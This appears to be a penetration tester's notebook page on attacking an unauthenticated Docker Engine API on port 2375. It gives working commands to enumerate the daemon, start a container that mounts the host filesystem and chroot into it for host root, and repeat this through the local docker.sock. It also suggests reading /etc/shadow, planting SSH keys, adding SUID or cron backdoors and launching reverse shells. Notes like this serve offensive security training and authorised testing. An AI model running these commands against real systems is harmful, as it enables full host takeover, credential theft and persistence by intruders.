---
tags: [service]
---
# 2375 - Docker Engine API

> An exposed, unauthenticated Docker daemon. Control of it is effectively **root on the host** — spin up a
> privileged container that mounts the host filesystem and walk out.
> Related: [[Service Enumeration Methodology]] · [[Linux PrivEsc MOC]] · [[Reverse and Bind Shells]] · [[Pivoting MOC]]

## What it is
Docker's remote API. **2375 = plaintext, no TLS, no auth**; 2376 = TLS (may still be unauthenticated). If you can
talk to it, you can create/start containers — and a container you control can mount the host's disk, giving you
root-equivalent access to the whole machine. This is a foothold *and* a privesc rolled into one.

## First moves — confirm reachable and unauthenticated
```bash
nmap -p2375,2376 -sV $IP
curl -s http://$IP:2375/version                 # daemon responds → you have control
docker -H tcp://$IP:2375 info                    # or drive it with the docker client
docker -H tcp://$IP:2375 ps                       # running containers
docker -H tcp://$IP:2375 images                   # available images
```

## Escape to host root — mount the host filesystem
The canonical attack: run a container that bind-mounts the host's `/` and chroot into it.
```bash
# Using an image already present on the target (check `docker images`):
docker -H tcp://$IP:2375 run -it -v /:/host <image> chroot /host /bin/bash
# Now you're root on the HOST filesystem:
#   read /root, /etc/shadow; drop an SSH key into /host/root/.ssh/authorized_keys → [[22 - SSH]]
#   or add a SUID shell / cron for a shell on the host itself. → [[Linux PrivEsc MOC]]
```
Pure API (no docker client) does the same via `POST /containers/create` + `/start` with the bind mount and a
reverse-shell command → [[Reverse and Bind Shells]].

## Same trick locally (privesc from a low-priv shell)
If you land a shell as a user in the **docker group**, the identical mount-`/`-and-chroot works against the local
socket `/var/run/docker.sock` — docker group ≈ root. → [[Linux PrivEsc MOC]]
```bash
docker run -v /:/host -it <image> chroot /host /bin/bash
```

## Pitfalls
- No image present to run? Pull a tiny one (`docker -H ... pull alpine`) if the host has egress, or use whatever
  `docker images` already lists.
- 2376/TLS may still accept anonymous clients — test it too, don't assume TLS means authenticated.
- Often reachable only internally → find it after a pivot and forward it. → [[Pivoting MOC]]
- The daemon runs as root, so anything you do through it is root — mind that you can trivially break the box.
